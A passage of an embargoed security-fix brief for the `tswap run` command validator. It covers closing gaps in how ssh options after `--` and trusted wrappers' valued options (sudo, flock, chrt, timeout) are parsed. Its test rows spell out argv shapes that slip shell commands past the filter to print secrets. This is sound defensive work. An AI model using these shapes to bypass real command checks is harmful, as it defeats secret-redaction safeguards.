# Brief T69: two gaps in `tswap run`'s refusals (ssh after `--`, valued wrapper options)

This body is authoritative; the amendment history at the end is a record only.

**Confidential until advisory GHSA-3qjj-r586-r785 is published.** Local branch `fix/t69` only, never pushed. Keep the
details in this file and in the code. Leave them out of any public file, commit message, issue, PR or release note
until the owner publishes the advisory (see Docs).

Found by brief T68a's implementer (its "Proposed issue"). Owner-approved as a private security fix, 2026-12-02.

**Base and order.** Branch `fix/t69` starts at `main` 4d5e7a0; every `Validation.cs` citation is at 4d5e7a0. Brief
T68a has merged (PR #478, merge 101f663), so T69 merges second. Before starting, merge `origin/main` (101f663 or later)
into `fix/t69` (a merge, never a rebase; stop and report on a conflict). Find each place by its member name, since T68a
moved lines, and apply "Interaction with T68a" below.

Read AGENTS.md and CLAUDE.md first, then `TswapCore/Validation.cs`:
- `ProgramPositions` `:271-297`, `WrappedCommand` `:307-329`;
- `Wrappers` `:545-556`, `SshValued` `:563`;
- `BashLauncherWalk` `:997-1056`, `TasksetOptionsUnclean` `:1073-1078`, `WrapperValued` `:1081-1106`,
  `WrapperLeadingPositional` `:1108-1111`, `CheckWrapper` `:1128-1220`;
- `ShellWhenNoCommand` `:1434-1435`, `TrustedWrappers` `:1437-1441`, `FlockRunsShell` `:1445-1464`, `ShortCluster`
  `:1468-1481`, `OwnOptions` `:1484-1497`, `CheckSsh` `:1706-1732`.

Then `TswapCli/Commands/RunCommand.cs:85-97` and `:265-286`, where `run` checks before and after substitution.
Tests: `TswapTests/InlineCodeBlockTests.cs` (`InlineCodeOrBlockedProgram_IsRefused` `:210-213`, the allowed theory
`:300-307`), `TasksetWalkTests.cs`, `BashLauncherRefusalTests.cs`, `WslgWalkTests.cs`.

**How to work.**
- One commit per task, test first, with a break-it-once check per key test. Until publication a commit message names
  only the task number, the member changed (`CheckSsh`, `WrapperValued`, …) and the row IDs (`S1`, `W13`), as in "run:
  refuse two argument shapes (T69 task N; CheckSsh; S1, S2)": never a test name, an argument shape or a line number.
  Put the break-it-once evidence (which line you changed, which test failed) in the report instead.
- Run `./runtests.sh --unit` after each task, and the full `./runtests.sh` at the end.
- No hardware suites, `ykman`, `sudo`, real YubiKeys or `~/.config/tswap`. Commits end with
  `Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>`. Use explicit-path commits. No push, no rebase.
- **No existing test's assertion or input changes.** Every row of `InlineCodeBlockTests`, `TasksetWalkTests`,
  `BashLauncherRefusalTests` and `WslgWalkTests` keeps its outcome. If one doesn't, stop and list it.
- No message contains a secret value.
- Stop and report when the brief can't be built as written.

## Scope

Three classes in `run`'s check (`Validation.GetBlockedInvocation`), designed from each program's own parser and
failing closed:
1. `ssh`'s destination and remote command when the options end with `--` (Task 1).
2. The options of `run`'s trusted wrappers (`TrustedWrappers`: `sudo`, `doas`, `timeout`, `nice`, `nohup`, `setsid`,
   `time`, `stdbuf`, `ionice`, `flock`, `chroot`, `taskset`, `chrt`) (Task 2). After this brief, every option word a
   trusted wrapper's own parser accepts before its command is modelled with its real arity, and any other option word
   is refused. Then `run`'s walk lands on the command the wrapper really runs. `taskset` is already closed this way
   (T64 C-F1, `TasksetOptionsUnclean`) and is unchanged.
3. The options of the shells `run` knows (`Interpreters`' shell entries: `sh`, `bash`, `zsh`, `dash`, `ksh`, `mksh`,
   `ash`, `tcsh`, `csh`, `fish`), every one that runs inline code, reads code from stdin, or names an init file that
   could be stdin (Task 3). `pwsh`, `powershell` and `cmd` were checked and need no change (Task 3, "Already closed").
4. The module, eval, preload and interactive options of `python` (all its names), `node`, `perl`, `php`, `lua`,
   `julia`, `osascript` and `expect` (Task 4): every one that runs code from an argument, reads code from stdin, or
   runs a standard-library module that does either.

A hole inside these four classes is a defect of this brief. The untrusted wrappers in `WrapperValued` (`strace`,
`ltrace`, `nsenter`, `runuser`, `npx`, `systemd-run`) and `wsl`/`wslg` are out of scope; see Out of scope. `env` isn't
a wrapper in `run`: it is in `BlockedCommands` (`:79`), so `run` refuses it outright.

## File ownership

| File | What this brief changes |
|---|---|
| `TswapCore/Validation.cs` | `CheckSsh`; `WrapperValued` (new entries, one removed); a new private `WrapperFlags`; a new private helper `TakesNextWord`; `WrappedCommand`, `CheckWrapper`, `OwnOptions` and `FlockRunsShell` read it; chrt's and flock's leading-positional rules; a new refusal in `CheckWrapper` |
| `TswapTests/RunWrapperOptionsTests.cs` (new) | Task 2's rows |
| `TswapTests/CommandTests.cs` | Task 2's rows C1 and C2 (after substitution); Task 4's Y42 `--env` row and C3, `RunWithFlagAndCodeTokens("code", "python3", "-m", "{{a}}")` (refused after substitution, naming the token; GLM r8 M-10) |
| `TswapTests/RunFileTokenTests.cs` | W26: `["chroot", "--", "-d", "install", "{{@cfg}}"]` refused, since the `--` change also fixes `ProgramWords` (GLM r8 M-11) |
| `TswapTests/BrokerTemplateConfigTests.cs` | the sanctioned moves of T68a rows and the new broker rows, each in its task's commit (Interaction with T68a) |
| `TswapTests/InlineCodeBlockTests.cs` | Task 1's and Task 3's rows, added to the existing theories (no existing row changes) |
| `TswapCore/Broker/Templates/BrokerTemplatePolicy.cs` (Task 4) | T68a's script probe `Script()` (`:787-799`): a valued option's separate value is never a script candidate (C1) |
| `TswapCore/Validation.cs` (Task 4) | `PythonSyntax` and the entries of `node`, `nodejs`, `perl`, `php`, `lua`, `julia`, `osascript`, `expect`; new private `PythonStdlibModules` and `PythonModuleAllowList`; `CheckInterpreter`'s `-m` handling; two new checks (a node `data:` import, a perl `-M`/`-m` value) |
| `TswapCore/Validation.cs` (Task 3) | `InterpreterSyntax` (five new fields; Task 4 adds three more), the shell entries of `Interpreters` (one syntax per shell instead of the shared `ShellSyntax`), `CheckInterpreter` |
| `docs/release-notes/` | nothing: T69 commits no release-note text. The line is given in the report and added in the release PR (Docs) |

## Task 1: ssh after `--`

**What is wrong.** `CheckSsh` (`:1706-1732`) skips `--` while it looks for the destination, then reads options again.
OpenSSH reads it differently (openssh-portable 7eb0ba1cbe23, `ssh.c`):
- `getopt` stops at `--` (`:742-743`), and ssh records it: `if (optind > 1 && strcmp(av[optind - 1], "--") == 0)
  opt_terminated = 1;` (`:1115-1116`).
- The next word is the destination, whatever it looks like (`:1121-1155`).
- Only when the options weren't terminated does ssh parse options again after the destination (`:1156-1159`, `if (ac
  > 1 && !opt_terminated) … goto again`). After `--`, every word after the destination is the remote command.

So `tswap run ssh -- -p {{x}} host` runs the remote command `{{x}} host` on a destination named `-p`. `run` reads `-p`
as an option, `{{x}}` as its value and `host` as the destination, and lets it through. Whether ssh then accepts `-p` as
a host is not something the check may rely on. At 7eb0ba1cbe23 ssh does refuse it: `ssh_valid_hostname` (`:1173`, defined in
`readconf.c:3498-3511`) rejects a leading `-`, so S1 and S2 end in `fatal("hostname contains invalid characters")`
there. Older releases have no such check (absent at V_8_2_P1 and V_8_7_P1, GLM r3 M-9), so the shape is real on them
when `-p` resolves (a `Host -p` alias, a resolver). The code change stands as fail-closed hardening. For the
advisory's version range the owner names the first release that has the check (`git log -S ssh_valid_hostname`)
(GLM r2 M-1).

**Design.** In `CheckSsh`, while no destination has been found, a word that is exactly `--` ends the options: the word
after it is the destination, whatever it starts with, and any word after the destination is refused with today's
remote-command reason (`:1732`). Before `--` nothing changes: clusters and valued letters are read as today. Because
`CheckSsh` refuses every word after the destination, it is already stricter than ssh's second option pass; that stays.
A `--` after the destination is already refused as a word after it.

Rows (`InlineCodeBlockTests`; theory placement as stated once under Task 1's `RefusedWithReason` paragraph):

| Row | argv | Expected |
|---|---|---|
| S1 | `["ssh", "--", "-p", "{{x}}", "host"]` | refused (destination `-p`, remote command `{{x}} host`) |
| S2 | `["ssh", "-i", "key", "--", "-oProxyCommand=x", "echo {{x}}"]` | refused |
| S3 | `["ssh", "--", "host", "echo {{x}}"]` | refused (already, kept as a pin) |
| S4 | `["ssh", "--", "deploy@host"]` | allowed |
| S5 | `["ssh", "-p", "2222", "--", "host"]` | allowed |
| S6 | `["ssh", "-i", "{{x}}", "--", "host"]` | allowed (the existing `:244` shape with `--`) |
| S7 | `["ssh", "-i", "--", "host"]` | allowed (`-i` takes `--` as its value, as getopt does; `host` is the destination) |

S1 and S2 also assert `Contains("runs the command in a remote shell")` (GLM r3 M-8). S8-S24 assert their fragment
too: S8-S11, S14-S16 and S18-S24 assert "runs a command", and S12 and S17 assert "reads its configuration from stdin"
(MiMo r9 M-4). A row that asserts a fragment lives only in `RefusedWithReason`, and appears in no other theory (GLM
r9 M4). Stated once for the whole brief (MiMo r10 Minor 2):
- S1, S2, S8-S24, every X row and every Y row (refused) go to `RefusedWithReason` only;
- S3 to S7, S13, S25, every XL row and every YL row go to the two existing theories, whose signatures don't change;
- W rows go to `RunWrapperOptionsTests` (W26 and W31 to `RunFileTokenTests`). Rows that assert a reason
fragment go into a new theory in `InlineCodeBlockTests`, `RefusedWithReason(string fragment, params string[] argv)`.
It asserts `NotNull` and `Contains(fragment)`. The existing theories keep their signatures (GLM r7 M-4).

**ssh options that run a command** (GLM r6 I4, controller ruling: `run` refuses them as the broker does). Some
ssh_config keywords make ssh run a command, or load a configuration that can:
- `ProxyCommand`, `LocalCommand` (run when `PermitLocalCommand` is set), `KnownHostsCommand`, `RemoteCommand` (the
  remote shell);
- `Match` (its `exec` criterion runs a command);
- `Include` (loads further configuration).

ssh_config(5) and `readconf.c` at openssh-portable 7eb0ba1cbe23 list them. `ProxyUseFdpass` only changes how
`ProxyCommand`'s output is used, so it needs no rule of its own.
- **Where the value is found** (round 8, every spelling; GLM r7 I-3). `o` and `F` are ordinary valued letters of
  ssh's getopt (`ssh.c:743-744`, the `SshValued` string). `CheckSsh`'s cluster walk reads them wherever they stand:
  - alone (`-o v`, `-F f`);
  - attached (`-oKey=v`, `-F/dev/stdin`);
  - at the end of a cluster with the value as the next word (`-vo Key=v`, `-vF /dev/stdin`);
  - inside a cluster with the rest of the word as the value (`-voKey=v`, `-vF/dev/stdin`).
- **How the key is read** (round 9; GLM r8 I-1, MiMo r8 Important 1). The check ports the code that reads an `-o`
  value, step by step. The value goes through `process_config_line` (`ssh.c:1083-1088`), and the code is
  openssh-portable 7eb0ba1cbe23 `misc.c:497-535` (`strdelim_internal` with `split_equals` set) and
  `readconf.c:1226-1245`:
  1. Trailing characters in ` \t\r\n\f` are stripped from the line (`readconf.c:1229-1234`).
  2. **One token** (`strdelim_internal`) is read as follows:
     - Find the first character in the set ` \t\r\n`, `"` or `=`.
     - None: the token is the rest of the line.
     - **A `"`:** delete that quote, then find the next `"`.
       - None: the token is "no token" (`NULL`), and ssh ignores the line.
       - Otherwise the token runs from its start up to that second quote, which ends it. The text before the
         first quote and the quoted text join, so `Pr"oxyCommand"` gives `ProxyCommand` and `""` gives an empty
         token.
       - After the quote, ` \t\r\n` are skipped.
     - **A whitespace character or `=`:** it ends the token. After it, ` \t\r\n` are skipped. If the delimiter was
       not `=` and the next character is `=`, that `=` and the ` \t\r\n` after it are skipped too (only one `=` is
       ever skipped).
  3. **The keyword** is the first token. If it is empty, the keyword is the second token, read the same way, once
     (`readconf.c:1240-1241`). A `NULL`, empty, `\n` or `#` keyword means ssh ignores the line (`:1242-1243`).
  4. The keyword is lower-cased in ASCII (`lowercase`, `:1245`) and compared with `proxycommand`, `localcommand`,
     `knownhostscommand`, `remotecommand`, `match` and `include`.

  So these all name `ProxyCommand`:
  - `ProxyCommand=v`, `ProxyCommand v`, `ProxyCommand = v`, ` ProxyCommand=v`, `pROXYcOMMAND=v`;
  - `"ProxyCommand"=v`, `"ProxyCommand" v`, ` "ProxyCommand" v`, `""ProxyCommand=v`, `Pr"oxyCommand"=v`;
  - `=ProxyCommand=v`, `ProxyCommand\t= v`, `ProxyCommand\n=v`.

  A line ssh ignores runs nothing, so the check allows it (an exact port, no guesswork).
- `CheckSsh` refuses an `-o` whose key is one of the six, and an `-F` whose value names stdin (`IsInputPath`). The
  `-F` reason: `'ssh -F <value>' reads its configuration from stdin or the terminal, which can name a command that
  runs` plus `WayOut`.
- In both reasons the key and value are printed through `Validation.Printable` (MiMo r7 M-6).
- `Match` and `Include` are refused by ssh itself as command-line options (`readconf.c:1923-1927`, `:2122-2126`).
  Refusing them here is an over-refusal, kept, and the code comment says so (GLM r8 M-8).
- `PKCS11Provider`, `SecurityKeyProvider`, `XAuthLocation` and `IdentityAgent` load or run a named file. That is code
  from a file, which `run`'s model allows, so they are not refused (GLM r10 M7).
- `ProxyJump` is not among the six: ssh runs `ssh -W` toward the jump host with arguments ssh derives itself, not a
  caller's command (MiMo r7 M-11).
- A key holding a placeholder is not judged before substitution (as in Task 2). A literal key with a placeholder
  value is judged: `ssh -oProxyCommand={{x}} host` is refused.
- Reason: `'ssh -o <Key>' runs a command, which can transform and print secrets past redaction.` plus `WayOut`.
- Rows (refused):
  - S8 `["ssh", "-oProxyCommand=sh -c 'echo {{x}}'", "host"]`;
  - S9 `["ssh", "-o", "localcommand=echo {{x}}", "-o", "PermitLocalCommand=yes", "host"]`;
  - S10 `["ssh", "-o", "KnownHostsCommand sh -c 'echo {{x}}'", "host"]`;
  - S11 `["ssh", "-o", "Include=/tmp/cfg", "host"]`;
  - S12 `["ssh", "-F", "/dev/stdin", "host"]`;
  - S14 `["ssh", "-voProxyCommand=sh -c 'echo {{x}}'", "host"]` (inside a cluster);
  - S15 `["ssh", "-vo", "ProxyCommand=sh -c 'echo {{x}}'", "host"]` (a cluster ending in `o`);
  - S16 `["ssh", "-o", " proxycommand = sh -c 'echo {{x}}'", "host"]` (leading space, case, ` = `);
  - S17 `["ssh", "-F/dev/stdin", "host"]`, `["ssh", "-vF/dev/stdin", "host"]` and `["ssh", "-vF", "/dev/stdin", "host"]`;
  - S18 `["ssh", "-o", "\"ProxyCommand\"=sh -c 'echo {{x}}'", "host"]` (quoted key);
  - S19 `["ssh", "-o", "=ProxyCommand=sh -c 'echo {{x}}'", "host"]` (empty first token);
  - S20 `["ssh", "-o", "proxycommand\t= sh -c 'echo {{x}}'", "host"]` (a tab, then `=`);
  - S21 `["ssh", "-o", " \"ProxyCommand\" sh -c 'echo {{x}}'", "host"]` (leading space, quoted key);
  - S22 `["ssh", "-o", "ProxyCommand\n=sh -c 'echo {{x}}'", "host"]` (a line feed before `=`);
  - S23 `["ssh", "-o", "\"\"ProxyCommand=sh -c 'echo {{x}}'", "host"]` (an empty quoted first token);
  - S24 `["ssh", "-o", "Pr\"oxyCommand\"=sh -c 'echo {{x}}'", "host"]` (a quote inside the key).
- Allowed, ignored by ssh: S25 `["ssh", "-o", "\"ProxyCommand=sh", "host"]` (no matching quote: `NULL`, the line is
  ignored).
- Rows (allowed): S13 `["ssh", "-o", "BatchMode=yes", "host"]` and `["ssh", "-o", "Port={{x}}", "host"]`.
- Break it once:
  - Drop the key rule: S8 to S11 must fail.
  - Read `o` only as a whole word (`-o`, `-o…`): S14 and S15 must fail.
  - Compare the key without trimming: S16 must fail.
  - Read `F` only as a whole word: S17 must fail.
  - Cut the key at space and `=` only: S20 and S22 must fail.
  - No quote handling: S18, S23 and S24 must fail.
  - No empty-first-token skip: S19 and S21 must fail.

Break it once: skip `--` again (today's code). S1 and S2 must fail.

## Task 2: the options of `run`'s trusted wrappers

**What is wrong.** `WrappedCommand` (`:307-329`) and `CheckWrapper`'s loop (`:1189-1217`) skip every word starting
with `-`. They skip the next word only when the option is exactly in `WrapperValued`. For a trusted wrapper they then
take the first positional, after `WrapperLeadingPositional`'s operand, as the command, and check nothing after it
(`:1212-1213`). So a valued option `run` doesn't know shifts the walk by one word:
- `tswap run flock --start 0 /run/lock/x bash -c 'echo {{x}}'`: `run` takes `0` as the lock file and `/run/lock/x` as
  the command; flock runs `bash -c`.
- An abbreviated long option does the same, which GNU `getopt_long` accepts: `timeout --sig KILL 5 bash -c …`.
- So does a short cluster ending in a valued letter: `timeout -fk 5 10 bash -c …`, `sudo -nu root bash -c …`.
- chrt and flock also have operand rules that `WrapperLeadingPositional` misreads (below).

The owner's preference, adopted here: rather than only list the missing options, close the class as T68a's rule T
does for the broker. A trusted wrapper's option word that this check can't explain is refused.

### The parsers (each table checked against the source cited; record it in a comment above the entry)

| Wrapper | Source | Takes the next word (short; long) | No value (short; long) | Missing from `WrapperValued` today |
|---|---|---|---|---|
| `sudo` | sudo-project/sudo 62dc2ea160e9, `src/parse_args.c:110` (`"+Aa:BbC:c:D:Eeg:Hh::iKklNnPp:R:r:SsT:t:U:u:Vv"`), long options `:113-146`; `-h` is `h::`, and sudo itself takes the word after a bare `-h` as the host when it doesn't start with `-` and isn't `VAR=value` (`:268-277`, `:370-383`), else `-h` is help and nothing runs, so listing `-h` as value-taking only over-reads where sudo runs nothing; its `WrapperValued` comment cites these lines so no later change "fixes" it to attached-only | `a C c D g h p R r T t U u`; `--auth-type --close-from --login-class --chdir --group --host --prompt --chroot --role --command-timeout --type --user --other-user` | `A B b E e H i K k l N n P S s V v`; `--background --preserve-env --edit --set-home --login --remove-timestamp --list --preserve-groups --shell --validate --askpass --bell --help --reset-timestamp --no-update --non-interactive --stdin --version` | `-c`, `--login-class` |
| `doas` | openbsd/src 03d53ff4bb1b, `usr.bin/doas/doas.c:338` (`getopt(argc, argv, "a:C:Lnsu:")`, no long options) | `a C u` | `L n s` | none |
| `timeout` | coreutils 4a2b8aa5d3e3, `src/timeout.c:102-107`, `:599` (`"+fk:pqs:v"`) | `k s`; `--kill-after --signal` | `f p q v`; `--foreground --preserve-status --quiet --verbose --help --version` | none |
| `nice` | coreutils 4a2b8aa5d3e3, `src/nice.c:57-63` (long options), `:140` (`"+n:"`); a word `-N`, `--N` or `-+N` whose next character after the sign is a digit is the legacy adjustment, `:123`) | `n`; `--adjustment` | `--help --version` | none |
| `nohup` | coreutils 4a2b8aa5d3e3, `src/nohup.c:100` (`parse_gnu_standard_options_only`) | none | `--help --version` | none |
| `setsid` | util-linux 902c296f8095, `sys-utils/setsid.c:60-64`, `:73` (`"+Vhcfw"`) | none | `c f w V h`; `--ctty --fork --wait --version --help` | none |
| `time` | GNU time 1.9 (Fedora `time-1.9-28`, the binary's option string `+af:o:pqvV` and its `--help`) | `f o`; `--format --output-file` | `a p q v V`; `--append --portability --quiet --verbose --help --version` | `--output-file` (`--output`, already listed, is getopt_long's abbreviation of it; keep it) |
| `stdbuf` | coreutils 4a2b8aa5d3e3, `src/stdbuf.c:50-52`, `:323` (`"+i:o:e:"`) | `i o e`; `--input --output --error` | `--help --version` | none |
| `ionice` | util-linux 902c296f8095, `schedutils/ionice.c:141-148`, `:157` (`"+n:c:p:P:u:tVh"`) | `n c p P u`; `--classdata --class --pid --pgid --uid` | `t V h`; `--ignore --help --version` | `-P`, `-u`, `--pgid`, `--uid` |
| `flock` | util-linux 902c296f8095, `sys-utils/flock.c:237-253`, `:274` (`"+:sexnoFuw:E:hV?"`); v2.41 `:212-225`, `:245` has neither `--start`, `--length` nor `--fd` | `w E`; `--timeout --wait --conflict-exit-code --start --length --fd` | `s e x n o F u h V`; `--shared --exclusive --unlock --nonblocking --nb --close --no-fork --verbose --fcntl --help --version` (`-c`/`--command` stay `FlockRunsShell`'s) | `--start`, `--length`, `--fd` |
| `chroot` | coreutils 4a2b8aa5d3e3, `src/chroot.c:56-58`, `:246` (`"+"`, long only) | `--groups --userspec` | `--skip-chdir --help --version` | none |
| `chrt` | util-linux 902c296f8095, `schedutils/chrt.c:451-472`, `:480` (`"+abdD:efiphmoOP:T:rRU:X:GvV"`); v2.41 `:397-413`, `:421` | `D P T U X`; `--sched-deadline --sched-period --sched-runtime --clamp-min --clamp-max` | `a b d e f i p h m o O r R G v V`; `--all-tasks --batch --deadline --deadline-overrun --ext --fifo --idle --pid --help --max --other --rr --reset-on-fork --reclaim-grub --verbose --version` | `-P`, `-U`, `-X`, `--clamp-min`, `--clamp-max`; and `-s`, listed today, is not a chrt option in either version: remove it |
| `taskset` | unchanged (`TasksetOptionsUnclean`, T64) | | | |

### Design

1. **`WrapperValued`.** Add the entries in the last column. Remove chrt's `-s`: the existing refused row with chrt
   (`InlineCodeBlockTests.cs:155`) is still refused, now by step 5 first (the closing rule reaches `-s` before the walk
   reaches `python -c`).
2. **`WrapperFlags`** (new, private): the no-value column per wrapper, exactly as listed, one dictionary like
   `WrapperValued`. A comment above each entry cites its source.
3. **`TakesNextWord(program, word)`** (new, private): true when `word` is exactly in `WrapperValued[program]`, or is a
   short cluster (one `-`, then two or more letters) whose letters before the last are all no-value letters of
   `program` (in `WrapperFlags` as `-x`) and whose last letter is a value-taking short letter (`-nu`, `-fk`, `-Eu`).
   `WrappedCommand`, `CheckWrapper`'s loop, `OwnOptions` and `FlockRunsShell` call it wherever they now test
   `valued.Contains(arg)`. `FlockRunsShell`'s own copy of flock's valued options (`:1447`) is deleted.
   **sudo's `VAR=value` operands (GLM r2 I-1).** sudo reads `VAR=value` operands in the same loop as its options and
   calls `getopt_long` again after each (sudo `parse_args.c:275-277`, `is_envar`, inside the `for (;;)` loop from
   `:282`), so an option may follow an env var: `sudo A=B -s rev {{x}}` runs `$SHELL -c 'rev {{x}}'`. A word is an env
   var operand, as `is_envar` decides, when its first character is neither `/` nor `=` and it holds `=`. `OwnOptions`
   passes over such words for sudo and goes on reading options; it still stops at `--` and at the first other word.
   The closing rule (step 5) uses the same walk as `OwnOptions`, one helper, so the two can't drift. The loops'
   existing env-var test (`:322`, `:1196`) reads `arg.Contains('=') && !arg.StartsWith('/')` today, and it must gain the
   `=` case. It becomes `is_envar`'s predicate exactly: the first character is neither `/` nor `=`, and the word
   holds `=` (MiMo r9 M-3). Env-var operands are read only before `--`, as `is_envar` is only consulted while sudo is
   still reading options (`parse_args.c:282-300`).
4. **Operands.**
   - **chrt.** The priority is skipped only when it is one or more ASCII digits and another word follows. Otherwise
     there is no priority and that word is the command. That is util-linux master's rule (`chrt.c:611-621`): with
     `--other`, `--batch`, `--idle`, `--ext` or `--deadline` the priority may be left out, so `chrt -o bash -c …` runs
     `bash`. v2.41
     (`:497`) always reads a priority and fails on a non-number, so the rule only over-refuses there.
   - **flock.** When its options hold `--fd` (separate or `--fd=N`), flock has no lock-file operand
     (`flock.c:358-381`: `use_fd` makes `argv[optind]` the command). The first positional is then the command.
   - The chrt rule applies in `WrappedCommand` and `CheckWrapper`'s loop. The flock rule applies there too, and in
     `FlockRunsShell`. With `--fd`, its "the lock file, then `-c` right after it" shortcut doesn't apply, since there
     is no lock file. A `-c`/`--command` among flock's own options is still flock's (`flock --fd 3 -c …`), and a `-c`
     after the command belongs to the command, so `flock --fd=3 sh -c …` is refused as `sh` (W19).
5. **The closing rule** (in `CheckWrapper`, for a `TrustedWrappers` program other than taskset, after the shell-option
   refusal at `:1144-1150` so that its messages stay, before the loop). Scan the wrapper's option words as the loop
   scans them: every word starting with `-` before the command, with values skipped through `TakesNextWord` and
   sudo's `VAR=value` operands passed over. The first option word that none of the following explains is refused:
   - exactly `--`;
   - `TakesNextWord`;
   - exactly a `WrapperFlags` entry;
   - `--name=value` where `--name` is a value-taking long option of the wrapper, or sudo's `--preserve-env=…` (which
     the parser declares `optional_argument`);
   - a short cluster whose letters are all no-value letters, or no-value letters followed by one value-taking letter
     with its value attached after it (`-s9`, `-sKILL`, `-n5`, `-hhost`, `-oL`, and ionice's `-c2n0`, where `c` takes
     the value `2n0`, so the rest is not read as letters);
   - for nice, a legacy adjustment (`-10`, `--5`, `-+5`): a word matching `^-[-+]?[0-9]`, which is the source's test
     at `nice.c:123`, `s[0] == '-' && c_isdigit (s[1 + (s[1] == '-' || s[1] == '+')])`. It doesn't match `+5` or `5`.

   Anything else is unexplained: an abbreviated long option (getopt_long would accept `--sig`; this check doesn't
   resolve prefixes, fail closed), an option the parser doesn't have, doas with any `--x` word, or a lone `-` (getopt
   reads it as an operand, which the walk would skip as an option: `flock - sh -ec …`; MiMo r2 M-D, GLM r2 M-3).
   **A word holding a placeholder is not judged here** (controller ruling 2026-12-02, MiMo r2 Fix-1): a `run` token
   (`{{name}}`, `{{name:…}}`, `{{@file}}`) or a broker placeholder (`{name}`) anywhere in the word, detected by
   `Contains('{')` (below). `run` checks the substituted argv again (`RunCommand.cs:269-287`) and refuses it there
   (C1, C2). The broker refuses it through T68a's `WrapperOptionsExplained` placeholder clause, with its own message
   (R15 unchanged). A placeholder only in an attached `=value` can't move the command, since such a word never takes
   the next word. Reason: `'<wrapper>' has an option tswap doesn't know ('<word>'): it may take the next word as its
   value, so where its command starts can't be told. Spell the option as '<wrapper> --help' lists it, not abbreviated,
   or put the command in a script.` Here `<word>` is `Validation.Printable(word)`, the word as typed, before
   substitution (MiMo r2 M-C, GLM r2 M-7). After substitution `run` prints its generic message, which doesn't repeat
   the word (`RunCommand.cs:274-286`). A secret value that lands in a trusted wrapper's option region (`timeout {{x}} …`
   with a value starting with `-`) is then refused after substitution: an accepted over-refusal.
   **After `--`** (GLM r7 M-5; scope stated in round 9). This rule applies to the **wrapper walks only**:
   `WrappedCommand`, `CheckWrapper`'s loop, `OwnOptionWords`, the closing rule and `FlockRunsShell`. Through
   `WrappedCommand` it also reaches `ProgramPositions`, `ProgramWords` and `BashLauncherWalk`. `CheckSsh` has its own
   `--` rule (Task 1). `CheckInterpreter` is not changed: it keeps reading options after `--` (`:1744`), which
   over-refuses for most interpreters and is exactly right for csh (below). The closing rule stops at `--`, as
   `OwnOptions` does.
   **Decided after getopt, so unaffected by `--`** (round 10, GLM r9 C1). `--` only ends a wrapper's *options*.
   Operand rules that a wrapper applies after getopt still apply to the words after `--`. Per walk, from each
   wrapper's source:
   - **flock:** its `FILE -c CMD` form is decided after getopt (`flock.c:358-381`: `IS_COMMAND_OPT(argv[optind + 1])`,
     and `-c` is not in the getopt string). So `flock -- FILE -c CMD` runs `$SHELL -c CMD`, and `FlockRunsShell`
     keeps its "lock file, then `-c` right after it" shortcut after `--`. `--fd`'s no-lock-file rule is an option,
     so it applies only before `--`. Row W27.
   - **chrt:** the priority-or-command rule (`chrt.c:611-621`) is after getopt, so it applies after `--` too
     (`chrt -- 10 bash` reads `10` as the priority). **chrt also skips one more `--` at exec** (round 11, GLM r10
     C1): `chrt.c:686-690` runs `argv += optind; if (argv[0] && strcmp(argv[0], "--") == 0) argv++; execvp(…)`.
     The order is the source's (round 12; GLM r11 C1, MiMo r11 I3). After getopt, which has consumed the first `--`:
     1. if the word is one or more ASCII digits and another word follows, it is the priority (`:611-622`);
     2. then one word `--` is skipped (`:687-690`);
     3. the next word is the command.

     This holds in every wrapper walk (`WrappedCommand`, `CheckWrapper`'s loop and so `ProgramPositions`/
     `ProgramWords`). So `chrt -o -- -- bash -c …` and `chrt -f -- 10 -- bash -c …` and `chrt 10 -- bash -c …` all
     land on `bash`. Rows W28-W34. With `-p`/`--pid`, chrt reads a pid and execs nothing (`chrt.c:611`, `:686`). The
     rule models only the exec path, so `-p` at worst over-refuses (GLM r12 M11, MiMo r12 Minor 7).
   - **No other wrapper skips a `--` at exec** (round 11 sweep):
     - flock `:358-389`;
     - sudo (its command is `argv[optind]` as given);
     - nice (`nice.c:161-162`, getopt returns -1 at `--`);
     - timeout `:640-645`;
     - chroot `:279-285`;
     - stdbuf, setsid, nohup, time;
     - ionice `:232-263`;
     - doas `:338`, `:366`;
     - taskset.

     GLM r10 checked the same list.
   - **timeout, chroot, taskset:** their leading operand (duration, new root, mask) is read after getopt. It is still
     the first word after `--`.
   - **sudo:** `VAR=value` operands are read inside the option loop only (`is_envar`, before `got_end_of_args`), so
     after `--` the first word is the command, `A=B` included. The shell options (`-s`, `-i`) are getopt options,
     so after `--` they belong to the command.
   - **nice:** its legacy `-N` test runs before getopt on each word (`nice.c:119-140`), but `--` reaches getopt,
     which ends the options. After `--`, `-5` is the command, as the walk reads it.
   - **nohup, setsid, stdbuf, ionice, time, doas:** getopt only, with no operand rule. After `--` the first word
     is the command. From `--` on, every word is an
   operand, as getopt reads it. `WrappedCommand` and `CheckWrapper`'s loop stop treating `-` words as options after
   it: today they skip `--` and go on skipping, so `chroot -- -d bash -c …` lands on the wrong word. Row W25
   `["chroot", "--", "-d", "bash", "-c", "echo {{x}}"]` is refused (`Program` `bash`); it is allowed today.
   **Every caller runs `GetBlockedInvocation` first** (`RunCommand.cs:89` before `:93`/`:97`;
   `BrokerTemplatePolicy.cs:265` first). So `WrappedCommand`'s walk past an unexplained option of a trusted wrapper,
   in `ProgramPositions` and `BashLauncherWalk`, never decides an outcome: the closing rule has already refused it
   (MiMo r7 M-8).
   **Placeholder test** (GLM r3 M-3): "holds a placeholder" is `word.Contains('{')`, as T68a's
   `WrapperOptionsExplained` already tests it. No copy of the broker's private placeholder regex is made. A literal `{`
   never spells a real option, and in an attached `=value` it can't move the command.
   **Stale comments to update** (GLM r3 M-7): `WrapperOptionsExplained`'s "walks as `WrappedCommand` does" (it now
   differs: no clusters and no chrt/flock operand rules there); its "a cluster's letters are never a
   `WrapperValued` letter" (the closing rule explains `-nu`-style clusters, GLM r5 M-8); and `RunCommand`'s "every
   reason ends with the way out", which the new reasons don't, and the same claim in `RunWindowsWordingTests`'
   `WayOutReasons` doc comment (a fixed 21-row list, so no test changes; MiMo r7 M-12). T68a's
   `WrapperOptionsExplained` (`Validation.cs:414-455` at 101f663) and rule F's `ChrootFolder`
   (`BrokerTemplatePolicy.cs:844-856`) still read `-` words after `--` as options. That only over-refuses and changes
   no row; their comments name the difference (GLM r8 M-9).
6. **sudo with no command** (controller ruling 2026-12-02, GLM r3 I-2; a tightening, fail closed). sudo with no
   command and no mode option starts the target user's shell reading stdin (sudo 62dc2ea160e9 `parse_args.c:532-543`,
   mode defaults to `MODE_RUN`; `:590-593`, `argc == 0 && mode == MODE_RUN` sets `MODE_IMPLIED_SHELL`). `sudo` joins
